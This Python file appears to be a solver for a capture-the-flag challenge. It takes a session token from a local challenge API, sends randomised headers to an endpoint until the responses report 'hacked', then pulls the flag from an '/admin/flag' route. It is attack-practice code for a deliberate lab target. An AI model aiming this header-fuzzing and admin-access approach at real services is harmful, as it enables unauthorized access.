import time
import random
import sys
from typing import Optional

import requests
from loguru import logger

from solve.helper import AbstractHelper as helper

class Solver:
    def __init__(self, link: Optional[str] = "http://0.0.0.0:8080/api",
                 magical_token: Optional[str] = "0nlyL33tHax0rsAll0w3d",
                 session_id: Optional[str] = None,
                 verify_points: Optional[bool] = False) -> None:

        self.link = link
        self.magical_token = magical_token
        self.session_id = session_id
        self.verify_points = verify_points
        if not session_id:  # get a session id
            r = requests.post(f"{link}/user/new-token",
                              auth=helper.BearerAuth(self.magical_token))
            try:
                self.session_id = r.json()["id"]
            except KeyError:
                raise KeyError("password is incorrect") from KeyError

        logger.info(f"session_id: {self.session_id}")

    def verify_solve(self, number):
        r = requests.get(f"{self.link}/user/points",
                         auth=helper.BearerAuth(self.session_id))
        resp = r.json()["points"]
        if (resp // 100) - 1 != number:
            return False
        return True

    def _put_random_headers(self, N, k):
        # to gain 1 imaginary_points for the session id
        collection_headers = helper.generate_headers(N, k)
        i = 0
        header_dict = {}
        while (i < N):
            time.sleep(0.2)  # to be nice
            header = random.choice(collection_headers)
            header_dict.update(header)
            r = requests.post(f"{self.link}/user/nothing-here",
                              auth=helper.BearerAuth(self.session_id), headers=header_dict)
            resp = r.json()["detail"]
            if "hacked" not in resp:
                logger.info("no points earned")
                continue
            else:
                if self.verify_points:
                    gained = self.verify_solve(i)
                    logger.info(gained)
                logger.info("points earned")
                i += 1
                collection_headers.remove(header)

    def get_flag(self, N, k):
        self._put_random_headers(N, k)

        r = requests.get(f"{self.link}/admin/flag",
                         auth=helper.BearerAuth(self.session_id))
        resp = r.json()["detail"]
        logger.info(f"flag: {resp}")


if __name__ == "__main__":
    if len(sys.argv) == 2:
        logger.info(f"sending requests to {sys.argv}")
        solver = Solver(sys.argv[1], verify_points=True)
    else:
        solver = Solver()

    solver.get_flag(10, 20)  # only 10 needed
